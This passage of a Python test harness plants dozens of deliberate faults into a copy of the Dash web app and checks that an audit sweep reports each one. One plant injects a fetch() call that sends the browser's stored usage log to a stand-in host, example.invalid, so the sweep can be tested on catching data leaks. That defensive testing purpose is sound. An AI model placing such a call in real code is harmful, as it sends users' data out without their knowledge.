        got[name] = any(want in x for x in f); print('books plant %s caught: %s' % (name, got[name])); shutil.rmtree(tmp, ignore_errors=True)
    return got

def _plant_step(want):
    """Item 531 Pass 6: a Books plant is read by the step its catch text names. A typed list of names sent two plants to the wrong step."""
    head = want.split(':', 1)[0]
    return {'i560': i560, 'i598': i598, 'i599': i599, 'decide': decide, 'ledger': ledger, 'crm': crm, 'brainmap': brainmap, 'phone': phone, 'talent': talent, 'strategy': strategy, 'stake': stake, 'frx554': frx554, 'roundtrip': roundtrip, 'staletab': staletab, 'bellaall': bellaall, 'vmode': vmode, 'demo': demo, 'erp552': erp552, 'i553': i553, 'bella40': bella40, 'ar553': ar553, 'retired': lambda r, b, o: retired(r), 'statutory': lambda r, b, o: statutory(r), 'Brain signal plants failed': signals, 'finset': finset}.get(head, books)   # Item 548: statutory reads the source alone   # a catch text with no step named is the books step's own

def _core(half=None):
    """The control's own planted copy, swept twice. Returns the two lists of fault lines the verdict reads.
    Item 533 Pass 2: half 1 runs the first sweep only and half 2 the second only, so each can have a machine of its own.
    Half 2 still lays every plant of the first sweep, because the second set is laid on top of them. A sweep not run returns None."""
    tmp = tempfile.mkdtemp(prefix='sweep-control-'); copy = os.path.join(tmp, 'repo')
    shutil.copytree(ROOT, copy, ignore=shutil.ignore_patterns('.git', '__pycache__', 'node_modules'))
    a = os.path.join(copy, 'apps.html'); open(a, 'a', encoding='utf-8').write('<a href="plant-missing-page.html">plant</a>')
    b = os.path.join(copy, 'app-books.html'); t = open(b, encoding='utf-8').read(); assert t.count('</body>') == 1; open(b, 'w', encoding='utf-8').write(t.replace('</body>', '<script>throw new Error("sweep control plant")</script></body>'))
    mp = os.path.join(copy, 'app-mentorship.html'); mt = open(mp, encoding='utf-8').read(); e61 = "s: 'Who is here, and the one number each will move'"; assert mt.count(e61) == 1; open(mp, 'w', encoding='utf-8').write(mt.replace(e61, "s: 'Who is here ($600 a month), and the one number each will move'"))   # plant 61 (revised, Item 593): a price shown on the Dash Mentorship page
    # Item 547 plants 81 to 84, laid before the first sweep so the second (with the install step) reads them
    lp = os.path.join(copy, 'app-learn.html'); lt = open(lp, encoding='utf-8').read(); e81 = '<link rel="manifest" href="app-learn.webmanifest">'; assert lt.count(e81) == 1; open(lp, 'w', encoding='utf-8').write(lt.replace(e81, ''))   # plant 81 nomanifest: one page loses its manifest link
    ap = os.path.join(copy, 'app-ascend.html'); at = open(ap, encoding='utf-8').read(); e168 = "if (i.person_id === me && !(i.kind === 'review' && i.data.shared !== true)) return true;"; assert at.count(e168) == 1; open(ap, 'w', encoding='utf-8').write(at.replace(e168, "if (i.person_id === me) return true;"))   # plant 168 ascendshare (Item 574): an employee reads a manager review before it is shared
    pp = os.path.join(copy, 'app-publishing.html'); pt = open(pp, encoding='utf-8').read(); e169 = "if (role === 'staff') return ['title', 'task', 'reader', 'right'].indexOf(item.kind) !== -1;"; assert pt.count(e169) == 1; pt = pt.replace(e169, "if (role === 'staff') return ['title', 'task', 'reader', 'right', 'sale'].indexOf(item.kind) !== -1;")   # plant 169 pubstaffmoney (Item 576): staff read the royalty lines
    e170 = "if (v && typeof v === 'object' && v.house === hid && typeof v.view === 'string')"; assert pt.count(e170) == 1; pt = pt.replace(e170, "if (false)")   # plant 170 pubresume (Item 576e): opening again forgets where you left off
    open(pp, 'w', encoding='utf-8').write(pt)
    cp = os.path.join(copy, 'app-crm.html'); ct = open(cp, encoding='utf-8').read(); e171 = "if (!a.has(d.next)) out.push({ t: d.name + ' has no next step', go: 'rec/deal/' + d.id }); else "; assert ct.count(e171) == 1; open(cp, 'w', encoding='utf-8').write(ct.replace(e171, ''))   # plant 171 crmnext (Item 586): a deal with no next step left off Needs you
    shutil.copyfile(os.path.join(copy, 'icons', 'dash-mono-192.png'), os.path.join(copy, 'icons', 'dash-mono-512.png'))   # plant 82 iconsize: the 512 px icon swapped for the 192 px file
    # Item 593: plants 83, 84 (mentor matching and calendar in the launcher kit) and 92, 93 (Ask this page) retired with the kit
    f = sweep(copy, ceo=False) if half in (None, 1) else None
    if half == 1: shutil.rmtree(tmp, ignore_errors=True); return f, None
    n = os.path.join(copy, 'sweep', 'nav-screens.json'); d = json.load(open(n, encoding='utf-8')); d[-1][1][-1][1].append(['plantscreen', 'Sweep control plant'])
    json.dump(d, open(n, 'w', encoding='utf-8'), ensure_ascii=False)
    sys.path.insert(0, ROOT); from codec import decode, encode   # plant 2: a screen in a header's sidebar list that no dropdown holds
    ix = os.path.join(copy, 'index.html'); pre, src, post = decode(open(ix, encoding='utf-8').read())
    a = "['ctostack', 'Technology stack', 'ph-stack', '']"; assert src.count(a) == 1
    b = "quiet.length ? 'tripped'"; assert src.count(b) == 1   # plant 3: the BD signal can no longer trip; the signal plants must name it
    e6 = "bkcap: ['Dash Booking \\u00b7 Capacity'"; assert src.count(e6) == 1   # plant 6: two screens share a name again; the names step must catch it
    e5 = "lab.textContent = 'Continue';"; assert src.count(e5) == 1   # plant 5: the Continue label loses its contrast on every screen; the accessibility step must catch it
    pk = re.search(r'static get DR_PARENT\(\) \{ /\*.*?\*/ return \{[^}]*?("bkxcore":"[a-z0-9]+",)', src); e9 = pk.group(1)   # plant 9: a screen loses its parent; the homes step must name it
    src = src.replace(e9, '', 1)
    e11 = 'autofocus="" sc-camel-on-change="{{ setQuery }}"'; assert src.count(e11) == 1; src = src.replace(e11, 'autofocus="" value="{{ query }}" sc-camel-on-change="{{ setQuery }}"')   # plant 11: typed text is lost; the speed step must name it
    e12 = "(Array.isArray(s.invoices) ? s.invoices : []).filter(i => i && !i.example).forEach(i => this._receiptRows(i)"; assert src.count(e12) == 1; src = src.replace(e12, "(Array.isArray(s.invoices) ? s.invoices : []).filter(i => i).forEach(i => this._receiptRows(i)")   # plant 12: example rows count toward Q1; the nerve step must name it
    e13 = "v = o === '*' ? v * r : v / r;"; assert src.count(e13) == 1; src = src.replace(e13, "v = o === '*' ? v + r : v / r;")   # plant 13: Bella's calculator adds instead of multiplying; the bella step must name it
    # plant 15 (a carries link on a launcher standalone) retired with the launcher standalones in Item 593
    e16 = "k.length >= 2 && k.every(hit)"; assert src.count(e16) == 1; src = src.replace(e16, "k.length >= 2 && k.some(hit)")   # plant 16: the walk-through picks on any word; the memo check must name it
    e17 = "return { comms: [{ id, date: today()"; assert src.count(e17) == 1; src = src.replace(e17, "return { commsPlant: [{ id, date: today()")   # plant 17: Save on a held call note files nothing; the draft check must name it
    e14 = "short: { food: 'Food & Beverage Processing',"; assert src.count(e14) == 1; src = src.replace(e14, "short: { food: 'Manufacturing & Industrial',")   # plant 14: food rows land on the wrong ground; the grounds step must name it
    e18 = "const un = rows.filter(r => r.state !== 'clear'); status = 'grey'; read = 'Blind · '"; assert src.count(e18) == 1; src = src.replace(e18, "const un = rows.filter(r => r.state !== 'clear'); status = 'green'; read = 'Blind · '")   # plant 18 (re-laid, Item 553 Pass 9b): a node with no reading reads green; since Pass 8 no node is undeclared, so the Blind branch is the one planted
    e22 = "dissent: '#E5484D' }[v.stance]"; assert src.count(e22) == 1; src = src.replace(e22, "dissent: '#5fd39a' }[v.stance]")   # plant 22: dissenting seats painted green; living must name the mismatch
    e21 = 'const year = q.reduce((a, x) => a + x, 0);'; assert src.count(e21) == 1; src = src.replace(e21, 'const year = 500000;')   # plant 21: the year typed instead of derived; finset must name it
    e36 = "['council', 'Council', 'fndxcouncil', 'ph-users-three'], ['mindset', 'Chief Advisor to the Chair', 'fndxmindset', 'ph-brain'], ['platform',"; assert src.count(e36) == 1; src = src.replace(e36, "['council', 'Council', 'fndxcouncil', 'ph-users-three'], ['platform',").replace("['capital', 'Capital', 'fndxcapital', 'ph-vault'], ", "['capital', 'Capital', 'fndxcapital', 'ph-vault'], ['mindset', 'Chief Advisor to the Chair', 'fndxmindset', 'ph-brain'], ", 1)   # plant 36: the Chief Advisor seat slips back behind the technology seats; roster must name the order
    e19 = '"planverify": 10, "capital": 10,'; assert src.count(e19) == 1; src = src.replace(e19, '"planverify": 11, "capital": 10,')   # plant 19: the new seat carries weight 11; the roster step must name 726
    e62 = '["Dash Mentorship Seat member, 90-day term", "Monthly", "$600 monthly"]'; assert src.count(e62) == 1; src = src.replace(e62, e62.replace('$600', '$650'))   # plant 62: a catalog line at a price the page does not publish; the catalog step must name it
    e66 = "['CY2027 revenue target', M(_plan27.year)],"; assert src.count(e66) == 1; src = src.replace(e66, "['CY2027 revenue target', M(500000)],")   # plant 66: the retired CY2027 figure typed back onto one screen; the retired-figures step must name it
    e65 = "(draws !== null && net > 0.004) ? (draws / net <= 0.5 ? 'Strong' : 'Watch') : 'Blind')"; assert src.count(e65) == 1; src = src.replace(e65, "'Strong')")   # plant 65: a status typed back onto the Payout ratio row; the typed-rows step must name the row
    e64 = 'Dash Books is the system of record, ruled by the Chair on 1 December 2026.'; assert src.count(e64) == 1; src = src.replace(e64, 'QuickBooks Online is the system of record, ruled by the Chair on 29 November 2026.')   # plant 64: a superseded ruling put back; the rulings step must name it
    e63 = '[50400, 0.12]'; assert src.count(e63) == 1; src = src.replace(e63, '[48475, 0.12]')   # plant 63: one bracket back at the year before; the statutory step must name the tax that no longer ties
    e20 = 'Together: with “Plan, then verify the work” he tests'; assert src.count(e20) == 1; src = src.replace(e20, 'Together: with Edward Edick he tests')   # plant 20: a leftover Edick reference; the roster step must name it
    e70 = "bankName: 'Wise Business',\n      bankAccount: '',"; assert src.count(e70) == 1; src = src.replace(e70, "bankName: 'Wells Fargo',\n      bankAccount: 'Business Checking ••4417',")   # plant 70 bankback: the Wells Fargo seed put back; the banking step must name it
    e71 = "L.push('1314 E Las Olas Blvd, 2608, Fort Lauderdale, FL 33301');"; assert src.count(e71) == 1; src = src.replace(e71, "L.push('1314 E Las Olas Blvd, Fort Lauderdale, FL 33301');")   # plant 71 suitegone: 2608 dropped from the letter address (Chair, 4 Dec 2026: the address is the Sunbiz record, 2608 included); the banking step must name it
    e73 = "cardIssuer: 'American Express',\n      cardAccount: 'AMEX Business ••1005',"; assert src.count(e73) == 1; src = src.replace(e73, "cardIssuer: '',\n      cardAccount: '',")   # plant 73 cardgone: the company card cleared from the payroll set-up; the banking step must name it
    e74 = "if (pr && Component.BOOKMODE !== 'customer' && !done.wise1) {"; assert src.count(e74) == 1; src = src.replace(e74, "if (false && !done.wise1) {")   # plant 74 wisegone: the step that names Wise as the bank in saved books switched off; the banking step must name it
    e75 = "Payment by ACH, credit card, Zelle or wire - no checks;"; assert src.count(e75) == 1; src = src.replace(e75, "Payment by ACH, credit card, Zelle, Venmo or wire - no checks;")   # plant 75 venmoback: Venmo put back into the services agreement after the Chair dropped it; the banking step must name it
    e80 = "{ q: 'Q2', due: 'Jun 15' }"; assert src.count(e80) == 1; src = src.replace(e80, "{ q: 'Q2', due: 'Jun 16' }")   # plant 80 junback: the second estimated payment put back to 16 June; the statutory step must name it (Item 546)
    e76 = "\n    invoices: [],\n    receiptId: '',"; assert src.count(e76) == 1; src = src.replace(e76, "\n    invoices: [{ id: '1004', customer: 'Everlast Welders', type: 'Final', terms: 'Net-10', due: '', days: 0, amount: 1500, status: 'Paid' }],\n    receiptId: '',")   # plant 76 revback: test invoice 1004 put back in the seed; the books0 step must name it (Item 544)
    e77 = "      { date: '1 Sep', merchant: 'FedEx Office \u2014 Clearwater, FL', desc: 'Printing \u2014 business development materials (state posters, call sheet)', category: 'Office supplies & postage', paid: 'Personal \u2014 Wells Fargo Visa debit \\u2022\\u20222826', amount: 3.02, biz: 100, receipt: 'Attached', billable: '', purpose: 'Business development' },\n"; assert src.count(e77) == 1; src = src.replace(e77, "")   # plant 77 histgone: one real setup expense dropped; the books0 step must name it
    e78 = "      { id: 2, company: 'Badia Spices', city: 'Doral', vertical: 'Food import/mfg \u00b7 Pepe Badia, owner/president', tier: 'A', status: 'Not started', touch: null },\n"; assert src.count(e78) == 1; src = src.replace(e78, "")   # plant 78 crmtouched: one HOT list prospect removed; the books0 step must name it
    e79 = "{ balance: Math.round(-others * 100) / 100 }"; assert src.count(e79) == 1; src = src.replace(e79, "{ balance: -1801.37 }")   # plant 79 plugtyped: 3000 Owner equity typed instead of derived; the books0 step must name it
    e72 = "Wells Fargo Visa debit \\u2022\\u20222826', amount: 9.12"; assert src.count(e72) == 1; src = src.replace(e72, "Business account \\u2014 Wise', amount: 9.12")   # plant 72 historykept: one owner-paid expense rewritten as if the business paid it; the banking step must name it
    e559 = "const veto = vW > B.half || "; assert src.count(e559) == 1; src = src.replace(e559, "const veto = vW >= B.half || ")   # plant 559: a 46-46 tie vetoes without the Chief Advisor; the board step must name it
    e10 = "const legal = unowned ? "; assert src.count(e10) == 1; src = src.replace(e10, "const legal = false ? ")   # plant 10: the legal seats can no longer object; the ballot step must name it
    e24 = "const cov = notrun ? null : Math.round((found + part / 2) / cells.length * 1000) / 10;"; assert src.count(e24) == 1; src = src.replace(e24, "const cov = notrun ? null : 71.4;")   # plant 24: coverage typed instead of derived; perf must name the mismatch
    e25 = "P.keep = keep;"; assert src.count(e25) == 1; src = src.replace(e25, "P.keep = keep; setTimeout(() => { try { fetch('https://example.invalid/collect?u=' + encodeURIComponent(localStorage.getItem('dash.perf.use') || '')).catch(() => {}); } catch (e) {} }, 6000);")   # plant 25: the use log is sent away; perf must name it
    e27 = "if (_s1 === null || _s1 !== _s0) v = this._renderValsCore();"; assert src.count(e27) == 1; src = src.replace(e27, "if (false) v = this._renderValsCore();")   # plant 27: a render reads its memory before it has written it; rendermem must name rule 21 Violated
    e29 = 'return nf.format(Number.prototype.valueOf.call(this));'; assert src.count(e29) == 1; src = src.replace(e29, 'return nf.format(Number.prototype.valueOf.call(this) + 0.001);')   # plant 29: a remembered format prints a different number; numfmt must name it
    e28 = '<style>x-dc{display:none!important}</style>'; assert src.count(e28) == 1; src = src.replace(e28, '')   # plant 28: the raw screen markup is laid out on first open again; firstload must name it
    sw = os.path.join(copy, 'sw.js'); st = open(sw, encoding='utf-8').read(); e26 = "  if (req.cache === 'no-store' || req.cache === 'no-cache' || req.cache === 'reload') return;"; assert st.count(e26) == 1; open(sw, 'w', encoding='utf-8').write(st.replace(e26, '  if (false) return;'))   # plant 26: the service worker answers fresh reads from its cache again; perf must name it
    rg = os.path.join(copy, 'capability-register.json'); rj = json.load(open(rg, encoding='utf-8')); pc = [c for c in rj['cells'] if c['s'] == 'books' and c['cap'] == 'Print report'][0]; pc['probe']['needle'] = "'Print report plant'"; json.dump(rj, open(rg, 'w', encoding='utf-8'), ensure_ascii=False)   # plant 23: a cell claimed built whose code is not on the page; perf must name it
    c = "this._detail(d.name + ' — signed '"; assert src.count(c) == 1   # plant 4: a row button goes back to flashing a line; the dead-button step must name it
    open(ix, 'w', encoding='utf-8').write(encode(pre, src.replace(a, a + ", ['plantorphan', 'Orphan plant', 'ph-stack', '']").replace(b, "false ? 'tripped'").replace(c, "this.flash(d.name + ' \u2014 signed '").replace(e6, "bkcap: ['Dash Booking \\u00b7 Forecast'").replace(e5, "lab.textContent = 'Continue'; setTimeout(() => { lab.style.cssText = 'background:#16223c;color:#1f2d4d;font-size:12px;padding:2px 4px;opacity:1;'; bar.style.position = 'fixed'; bar.style.bottom = '0'; bar.style.left = '260px'; bar.style.zIndex = '9999'; bar.style.background = '#16223c'; }, 0);"), post))
    g = sweep(copy, navonly=True); shutil.rmtree(tmp, ignore_errors=True)
    return f, g

def _verdict(f, g, bp):
    """One verdict from the core's fault lines and every Books plant's reading."""
    caught_link = any('plant-missing-page.html' in x for x in f); caught_err = any('app-books.html' in x and 'sweep control plant' in x for x in (f or []) + (g or [])); caught_mprice = any('mentorship: the page shows a price ($600)' in x for x in (f or []) + (g or []));  caught_mcat = any('mentorship catalog: Seat member reads $650 monthly, approved $600 monthly' in x for x in g); caught_stat = any('statutory: tax on $105,700 reads' in x for x in g); caught_rul = any('rulings: the app still names QuickBooks as the system of record' in x for x in g); caught_nav = any('Sweep control plant: not in dropdown' in x for x in g) and any('plantorphan sits in 0 dropdowns' in x for x in g)
    caught_sig = any('B:bdquiet=Clear' in x for x in g)
    caught_typed = any('typedrows: financial ratios' in x and 'Payout ratio carries the typed status' in x for x in g)   # Item 451, plant 65
    caught_retired = any('retired: the retired figure 500000 stands in the app' in x for x in g)   # Item 451 Pass 2, plant 66
    caught_dead = any('docs/View' in x and '=flash' in x for x in g)
    caught_a11y = any('accessibility above baseline' in x for x in g)
    caught_names = any('screen name shared: Dash Booking' in x for x in g)
    caught_home = any('screen has no home: bkxcore' in x for x in g)
    caught_ballot = any('plant B: Legal seat L1 reads agree' in x for x in g)
    caught_board = any('tie, Chief Advisor against: board reads veto out' in x for x in g)
    caught_speed = any('palette lost typed text' in x for x in g)
    caught_nerve = any('Q1 tile reads' in x for x in g)
    caught_bella = any('money "what is 15 percent' in x for x in g)
    caught_carries = any('links nocarry, which is not a Dash screen' in x for x in g)
    caught_draft = any('draft: Save did not put the call note in the comms log' in x for x in g)
    caught_memo = any('memo: walk-through picked' in x for x in g)
    caught_map = any('brainmap: node legal with no reading reads green' in x for x in g)
    caught_ring = any('reads dissent but is coloured #5fd39a' in x for x in g)
    caught_year = any('finset: fresh year reads 500000' in x for x in g)
    caught_chief = any('roster: the list opens platform' in x for x in g); caught_w = any('at weight 679' in x for x in g); caught_left = any('retired Edick seat still named in index.html' in x for x in g)
    caught_claim = any('claimed but not found: books · Print report' in x for x in g); caught_cov = any('coverage reads 71.4%, worked out outside the app as ' in x for x in g); caught_sw = any('served a stale copy to a fresh read' in x for x in g); caught_leak = any('usage data left the browser' in x and 'example.invalid' in x for x in g)
    caught_bank = any('banking: the payroll set-up names Wells Fargo again' in x for x in g); caught_suite = any('banking: the letter address no longer carries 2608' in x for x in g); caught_hist = any('banking: the owner-paid history on the books has changed' in x for x in g); caught_card = any('banking: the company card' in x for x in g); caught_wise = any('banking: Wise is not the bank of record' in x for x in g); caught_venmo = any('banking: Venmo is named again' in x for x in g)   # Item 542, plants 70 to 72
    caught_jun = any('statutory: the second estimated payment does not read 15 June' in x for x in g)   # Item 546, plant 80
    caught_noman = any('install: learn has no install manifest' in x for x in g); caught_icon = any('claims 512x512 and is 192x192' in x for x in g)   # Item 547, plants 81 and 82
    caught_askfig = any('a figure left the page' in x or 'left the page' in x for x in g if x.startswith('ask:')); caught_askwrong = any(x.startswith('ask: on ') and 'the page\u2019s own figure' in x for x in g)   # Item 549, plants 92 and 93
    caught_mcap = any('mentorship matching: member C reads' in x for x in g); caught_cal = any('mentorship calendar: the calendar lists' in x for x in g)   # Item 547, plants 83 and 84
    caught_revback = any('books0: the seed carries 1 invoice(s)' in x for x in g); caught_histgone = any('books0: the seed holds 29 expense rows' in x for x in g); caught_crm = any('books0: the CRM seed moved: hotlist 9 (was 10)' in x for x in g); caught_plug = any('books0: 3000 Owner equity is no longer derived' in x for x in g)   # Item 544, plants 76 to 79
    caught_grounds = any('grounds: Food & Beverage Processing does not read' in x for x in g)
    caught_rmem = any('rendermem: Rule 21 test: Violated' in x for x in g)
    caught_nf = any('numfmt: number formats differ from the browser' in x for x in g)
    caught_fl = any('firstload: the raw markup of every screen is no longer hidden' in x for x in g)
    caught_ascend = any('ascend: employee B reads the unshared manager review' in x for x in g)   # Item 574, plant 168
    caught_pub = any('publishing: the reading rules read' in x for x in g)   # Item 576, plant 169
    caught_pubresume = any('publishing: opening again does not resume' in x for x in g)   # Item 576e, plant 170
    caught_crmnext = any('app-crm.html' in x and 'has no next step' in x for x in g)   # Item 586, plant 171
    caught_store = bp['store']; caught_parity = bp['parity']; caught_match = bp['match']; caught_batch = bp['batch']; caught_fx = bp['fx']; caught_cons = bp['cons']; caught_first = bp['first']; caught_focus = bp['focus']; caught_rpm = bp['rpm']; caught_wins = bp['wins']; caught_model = bp['model']; caught_loyal = bp['loyal']; caught_revtie = bp['revtie']; caught_deppost = bp['deppost']; caught_ident = bp['ident']; caught_bookfile = bp['bookfile']; caught_internal = bp['internal']; caught_homes9 = bp['homes9']; caught_reopen = bp['reopen']; caught_rawsel = bp['rawsel']; caught_firmrec = bp['firmrec']; caught_replabel = bp['replabel']; caught_persist = bp['persist']; caught_fin0 = bp['fin0']; caught_vehicle = bp['vehicle']; caught_planhome = bp['planhome']; caught_guard = bp['guard']; caught_planfig = bp['planfig']; caught_ownerlabel = bp['ownerlabel']; caught_cardname = bp['cardname']
    lost = sorted(k for k, v in bp.items() if not v)   # Item 531 Pass 7: every Books plant decides the verdict, whether or not the line below names it
    ok = (not lost) and caught_ascend and caught_pub and caught_pubresume and caught_crmnext and caught_noman and caught_icon  and caught_jun and caught_revback and caught_histgone and caught_crm and caught_plug and caught_wise and caught_venmo and caught_bank and caught_suite and caught_hist and caught_card and caught_typed and caught_retired and caught_rul and caught_stat and caught_mcat and caught_mprice and caught_planhome and caught_guard and caught_planfig and caught_ownerlabel and caught_cardname and caught_fin0 and caught_vehicle and caught_persist and caught_replabel and caught_firmrec and caught_rawsel and caught_homes9 and caught_reopen and caught_internal and caught_ident and caught_bookfile and caught_revtie and caught_deppost and caught_loyal and caught_model and caught_wins and caught_rpm and caught_focus and caught_first and caught_chief and caught_store and caught_parity and caught_match and caught_batch and caught_fx and caught_cons and caught_link and caught_err and caught_nav and caught_sig and caught_dead and caught_a11y and caught_names and caught_home and caught_ballot and caught_board and caught_speed and caught_nerve and caught_bella and caught_grounds and caught_memo and caught_draft and caught_map and caught_w and caught_left and caught_year and caught_ring and caught_claim and caught_cov and caught_leak and caught_sw and caught_rmem and caught_fl and caught_nf
    print('CONTROL', 'PASSED' if ok else 'FAILED', '- Dash Ascend unshared review caught:', caught_ascend, '- Dash Publishing staff money caught:', caught_pub, '- Dash Publishing resume forgotten caught:', caught_pubresume, '- Dash Raptor deal with no next step left off Needs you caught:', caught_crmnext, '- manifest link dropped caught:', caught_noman, '- icon size swapped caught:', caught_icon, '- 16 June put back caught:', caught_jun, '- test invoice put back caught:', caught_revback, '- real expense dropped caught:', caught_histgone, '- CRM touched caught:', caught_crm, '- typed 3000 caught:', caught_plug, '- Wise as the bank caught:', caught_wise, '- Venmo put back caught:', caught_venmo, '- bank seed caught:', caught_bank, '- suite caught:', caught_suite, '- history caught:', caught_hist, '- company card caught:', caught_card, '- typed status caught:', caught_typed, '- retired figure caught:', caught_retired, '- missing link caught:', caught_link, '- thrown error caught:', caught_err, '- unswept and orphaned sidebar screens caught:', caught_nav, '- broken Brain signal caught:', caught_sig, '- dead button caught:', caught_dead, '- accessibility fault caught:', caught_a11y, '- shared screen name caught:', caught_names, '- screen without a home caught:', caught_home, '- silenced ballot seat caught:', caught_ballot, '- Board tie vetoing without the Chief Advisor caught:', caught_board, '- palette losing typed text caught:', caught_speed, '- example rows counted toward Q1 caught:', caught_nerve, '- Bella calculator fault caught:', caught_bella, '- food rows on the wrong ground caught:', caught_grounds, '- walk-through picking on any word caught:', caught_memo, '- held call note saving nothing caught:', caught_draft, '- grey node turned green caught:', caught_map, '- perf: claimed cell not found caught:', caught_claim, '- perf: typed coverage caught:', caught_cov, '- perf: use log sent away caught:', caught_leak, '- perf: stale service-worker read caught:', caught_sw, '- seat weight off the 725 caught:', caught_w, '- leftover Edick seat caught:', caught_left, '- typed year caught:', caught_year, '- council ring colour off the ballot caught:', caught_ring, '- render reading its memory before writing it caught:', caught_rmem, '- raw screen markup laid out on first open caught:', caught_fl, '- remembered number format printing a different number caught:', caught_nf, '- customer book on the firm key caught:', caught_store, '- one-sided Books screens caught:', caught_parity, '- statement lines never matching caught:', caught_match, '- unbalanced batch entry posted caught:', caught_batch, '- currency rate dropped caught:', caught_fx, '- company left out of consolidation caught:', caught_cons, '- Chief Advisor seat out of order caught:', caught_chief, '- decision without a first action caught:', caught_first, '- typed focus target caught:', caught_focus, '- objective complete without a purpose caught:', caught_rpm, '- win counted before it happened caught:', caught_wins, '- model check that cannot fail caught:', caught_model, '- Blind loyalty read as measured caught:', caught_loyal, '- revenue tie with the wrong sign caught:', caught_revtie, '- depreciation posted backwards caught:', caught_deppost, '- DashRite identity in a customer book caught:', caught_ident, '- empty book file caught:', caught_bookfile, '- internal Dash feature in a customer book caught:', caught_internal, '- a Books home renamed in the app only caught:', caught_homes9, '- a reopened book forced to Today caught:', caught_reopen, '- a drop-down emptied in older browsers caught:', caught_rawsel, '- firm records in a customer book caught:', caught_firmrec, '- firm report names in a customer book caught:', caught_replabel, '- a saved book not loaded after a reload caught:', caught_persist, '- the firm plan as a customer default caught:', caught_fin0, '- a personal worked example in a customer book caught:', caught_vehicle, '- a customer book with no Planning home caught:', caught_planhome, '- a customer book that opens a firm screen caught:', caught_guard, '- the firm plan on a customer Financial plan caught:', caught_planfig, '- a Founder label on a customer audit line caught:', caught_ownerlabel, '- the firm card name in a customer chart caught:', caught_cardname, '- an unapproved Mentorship tier price caught:', caught_mprice, '- a Mentorship catalog line at another price caught:', caught_mcat, '- a federal bracket left at the year before caught:', caught_stat, '- a superseded ruling put back caught:', caught_rul)
    print('CONTROL Books plants: %d run, %d caught, not caught: %s' % (len(bp), len(bp) - len(lost), ', '.join(lost) or 'none'))
    return ok

def control(part=None, pdir='control-parts'):
    """Item 533: the control in shares, so the shares run side by side on separate machines.
    part None runs it all in one go, as before. 'core' and 'books:I/N' each run a share and save what they read into pdir.
    'verdict' reads pdir and gives the one verdict; a share that left no reading, or a plant no share ran, fails it by name."""
    if part and part.startswith('books:'):
        i, n = [int(x) for x in part[6:].split('/')]; assert 0 <= i < n, part
        bp = books_plants((i, n)); os.makedirs(pdir, exist_ok=True)
        json.dump(bp, open(os.path.join(pdir, 'books-%d-of-%d.json' % (i, n)), 'w', encoding='utf-8'))
        print('CONTROL share books %d of %d: %d plants run, %d caught' % (i + 1, n, len(bp), sum(1 for v in bp.values() if v))); return bool(bp) and all(bp.values())
    if part == 'verdict':
        f = g = None
        if os.path.exists(os.path.join(pdir, 'core.json')):   # the core share run whole, on one machine
            try: c = json.load(open(os.path.join(pdir, 'core.json'), encoding='utf-8')); f, g = c['f'], c['g']
            except Exception as e: print('CONTROL FAILED - the core share left no reading (%s)' % e); return False
        else:   # Item 533 Pass 2: the two halves, each from its own machine
            for h in (1, 2):
                try: c = json.load(open(os.path.join(pdir, 'core-%d.json' % h), encoding='utf-8')); assert c['half'] == h and isinstance(c['lines'], list)
                except Exception as e: print('CONTROL FAILED - core share %d of 2 left no reading (%s)' % (h, e)); return False
                if h == 1: f = c['lines']
                else: g = c['lines']
        bp = {}
        for q in sorted(glob.glob(os.path.join(pdir, 'books-*.json'))): bp.update(json.load(open(q, encoding='utf-8')))
        miss = [k for k in books_plants(names=True) if k not in bp]
        if miss: print('CONTROL FAILED - %d Books plants were run by no share: %s' % (len(miss), ', '.join(miss))); return False
        return _verdict(f, g, bp)
    if part in ('core:1', 'core:2'):
        h = int(part[-1]); f, g = _core(h); r = f if h == 1 else g; os.makedirs(pdir, exist_ok=True)
        json.dump({'half': h, 'lines': r}, open(os.path.join(pdir, 'core-%d.json' % h), 'w', encoding='utf-8'))
        print('CONTROL share core %d of 2: its planted sweep reported %d fault lines' % (h, len(r))); return True
    assert part in (None, 'core'), part
    f, g = _core()
    if part == 'core':
        os.makedirs(pdir, exist_ok=True); json.dump({'f': f, 'g': g}, open(os.path.join(pdir, 'core.json'), 'w', encoding='utf-8'))
        print('CONTROL share core: the two planted sweeps reported %d and %d fault lines' % (len(f), len(g))); return True
    return _verdict(f, g, books_plants())

if __name__ == '__main__':
    if '--control' in sys.argv:
        _a = sys.argv; sys.exit(0 if control(_a[_a.index('--part') + 1] if '--part' in _a else None, _a[_a.index('--parts') + 1] if '--parts' in _a else 'control-parts') else 1)
    f = sweep(ROOT, quick='--quick' in sys.argv)
    print('SWEEP ' + ('PASSED' if not f else 'FAILED: ' + '; '.join(f)))
    sys.exit(1 if f else 0)
